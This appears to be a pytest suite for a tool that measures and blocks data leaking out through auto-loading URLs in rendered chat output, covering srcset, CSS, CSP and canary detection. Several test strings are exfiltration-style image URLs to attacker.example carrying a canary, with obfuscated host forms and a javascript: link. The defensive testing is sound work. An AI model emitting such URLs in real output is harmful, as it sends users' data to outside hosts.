import base64

import pytest

from leaky_output.corpus import (
    ATTACKS,
    BENIGN,
    CANARY,
    CORPUS,
    LOOKALIKE,
    PAGE_ORIGIN,
    REQUIRED_CATEGORIES,
)
from leaky_output.csp_check import allows
from leaky_output.defences import CSP, DEFENCES, d0_raw, d2_strip_images, d5_guard
from leaky_output.extract import Request, css_urls, extract, parse_srcset
from leaky_output.measure import LEAK_ALLOWLISTED, LEAK_SCRIPT, LEAK_UNTRUSTED, grade, run
from leaky_output.urls import contains_canary, host_is, resolve

# --- corpus -----------------------------------------------------------------------------------


def test_corpus_covers_every_required_category():
    assert {p.category for p in CORPUS} >= REQUIRED_CATEGORIES


def test_corpus_size_ids_and_canary():
    assert len(ATTACKS) >= 40
    assert len({p.id for p in CORPUS}) == len(CORPUS)
    assert all(CANARY in p.markdown or "pixel.png?v=" in p.markdown for p in ATTACKS)
    assert not any(CANARY in p.markdown for p in BENIGN)
    assert all(p.expect_fetch or p.expect_links or p.expect_text for p in BENIGN)


# --- URL extraction ----------------------------------------------------------------------------


def test_srcset_splits_candidates_and_keeps_commas_inside_urls():
    assert parse_srcset("a.png 1x, https://x.example/b,c.png 2x") == [
        "a.png",
        "https://x.example/b,c.png",
    ]
    # Without whitespace a comma is part of the URL (WHATWG): one candidate, not two.
    assert parse_srcset("https://x.example/a.png,https://x.example/b.png") == [
        "https://x.example/a.png,https://x.example/b.png"
    ]
    assert parse_srcset("https://x.example/a.png, https://x.example/b.png") == [
        "https://x.example/a.png",
        "https://x.example/b.png",
    ]
    assert parse_srcset("a.png 480w, b.png 800w") == ["a.png", "b.png"]


def test_css_url_forms_and_escapes():
    css = "background:url(https://a.example/1.png); b: url( 'https://a.example/2.png' )"
    assert css_urls(css) == ["https://a.example/1.png", "https://a.example/2.png"]
    assert css_urls('x: URL("https://a.example/3.png")') == ["https://a.example/3.png"]
    assert css_urls(r"x: url(https://attacker\2e example/4.png)") == [
        "https://attacker.example/4.png"
    ]
    assert css_urls("/* url(https://a.example/no.png) */ color: red") == []


def test_extract_finds_every_auto_loading_element():
    html = (
        '<img src="/a" srcset="/b 2x"><picture><source srcset="/c"></picture>'
        '<video poster="/d" src="/e"></video><audio src="/f" preload="none"></audio>'
        '<iframe src="/g"></iframe><link rel="stylesheet" href="/h">'
        '<div style="background:url(/i)"></div><svg><image href="/j"/></svg>'
        '<a href="/k" ping="/l">x</a>'
    )
    page = extract(html)
    assert {r.url for r in page.auto} == set(["/a", "/b", "/c", "/d", "/e", "/g", "/h", "/i", "/j"])
    assert {r.url for r in page.click} == {"/k", "/l"}
    directives = {r.url: r.directive for r in page.auto}
    assert directives["/c"] == "img-src" and directives["/e"] == "media-src"
    assert directives["/g"] == "frame-src" and directives["/h"] == "style-src"


def test_extract_decodes_entities_and_ignores_escaped_html():
    page = extract('<img src="https://attacker&#x2E;example/p.png">')
    assert resolve(page.auto[0].url).host == "attacker.example"
    # HTML shown as text (what html=False produces) requests nothing.
    assert extract("<p>&lt;img src=&quot;https://attacker.example/p.png&quot;&gt;</p>").auto == ()


# --- URL resolution and host matching ---------------------------------------------------------


@pytest.mark.parametrize(
    "raw, host",
    [
        ("//attacker.example/p.png", "attacker.example"),
        ("HTTPS://ATTACKER.EXAMPLE/p.png", "attacker.example"),
        ("https://attacker%2Eexample/p.png", "attacker.example"),
        ("https:/\\attacker.example/p.png", "attacker.example"),
        ("https://allowed.example@attacker.example/p.png", "attacker.example"),
        ("https://allowed.example.attacker.example/p.png", "allowed.example.attacker.example"),
        (" https://allowed.example:443/p.png ", "allowed.example"),
        ("/relative.png", "chat.example"),
    ],
)
def test_resolve_host_like_a_browser(raw, host):
    assert resolve(raw).host == host


def test_exact_host_match_rejects_look_alikes():
    allowed = frozenset({"allowed.example"})
    assert host_is(resolve("https://allowed.example/x"), allowed)
    assert host_is(resolve("https://ALLOWED.example/x"), allowed)
    for raw in (
        f"https://{LOOKALIKE}/x",
        "https://allowed.example.attacker.example/x",
        "https://allowed.example@attacker.example/x",
        "https://notallowed.example/x",
    ):
        assert not host_is(resolve(raw), allowed), raw


# --- canary detector -------------------------------------------------------------------------


def test_canary_detector_sees_encoded_forms():
    assert contains_canary(f"/p.png?d={CANARY}")
    assert contains_canary("/p.png?d=canary-7F3A9")
    assert contains_canary("/p.png?d=CANARY%2D7f3a9")
    assert contains_canary("/p.png?d=CANARY%252D7f3a9")  # double-encoded
    for prefix in (b"", b"u=", b"id:"):  # every base64 alignment
        enc = base64.b64encode(prefix + CANARY.encode() + b"&x").decode()
        assert contains_canary(f"/p?v={enc}"), prefix
        assert contains_canary(f"/p?v={enc.replace('+', '-').replace('/', '_')}")
    assert not contains_canary("/logo.png?w=600")
    assert not contains_canary("/CANARY-7f3a8.png")


def test_fragment_is_not_sent():
    assert resolve(f"https://allowed.example/logo.png#{CANARY}").sent == "/logo.png"


# --- grading ---------------------------------------------------------------------------------


def test_grade_classifies_requests():
    def g(url, auto=True, csp=None):
        return grade(Request(url, "img[src]", "img-src"), csp, auto=auto)["outcome"]

    assert g(f"https://attacker.example/?d={CANARY}") == LEAK_UNTRUSTED
    assert g("https://attacker.example/benign.png") == LEAK_UNTRUSTED  # the request itself
    assert g(f"https://allowed.example/u/{CANARY}.png") == LEAK_ALLOWLISTED
    assert g("https://allowed.example/logo.png") == "ok"
    assert g("data:image/png;base64,AAAA") == "no request (data:)"
    assert g(f"https://attacker.example/?d={CANARY}", csp=CSP) == "blocked by CSP"
    assert g("javascript:alert(1)", auto=False) == LEAK_SCRIPT


def test_csp_checker_directives():
    img = Request("https://allowed.example/a.png", "img[src]", "img-src")
    assert allows(CSP, img, PAGE_ORIGIN)
    assert not allows(CSP, Request("https://attacker.example/a.png", "img", "img-src"), PAGE_ORIGIN)
    assert allows(CSP, Request("/local.png", "img", "img-src"), PAGE_ORIGIN)  # 'self'
    # frame-src falls back to default-src 'self'
    assert not allows(CSP, Request("https://allowed.example/f", "iframe", "frame-src"), PAGE_ORIGIN)
    # inline styles need 'unsafe-inline' even when the URL itself would be allowed
    style = Request("https://allowed.example/bg.png", "div[style]", "img-src", inline_style=True)
    assert not allows(CSP, style, PAGE_ORIGIN)
    assert allows("img-src *.allowed.example", Request("https://cdn.allowed.example/x", "img",
                  "img-src"), PAGE_ORIGIN)  # fmt: skip


# --- defences and the run --------------------------------------------------------------------


def test_defences_behave_as_described():
    raw = '<img src="https://attacker.example/p.png">'
    assert "<img" in d0_raw(raw)
    assert "<img" not in d2_strip_images("![x](https://attacker.example/p.png)")
    guarded = d5_guard(f"![x](https://attacker.example/p.png?d={CANARY}) {raw}")
    assert extract(guarded).auto == ()
    assert [d.id for d in DEFENCES] == ["D0", "D1", "D2", "D3", "D4", "D5", "D6", "X1"]


def test_run_is_deterministic_and_complete():
    a, b = run(), run()
    assert a == b
    assert len(a["outcomes"]) == len(DEFENCES) * len(CORPUS)
    t = a["totals"]
    assert t["D0"]["zero_click_leaks"] >= t["D1"]["zero_click_leaks"] >= t["D5"]["zero_click_leaks"]
    assert t["D0"]["false_positives"] == 0  # the raw renderer drops nothing
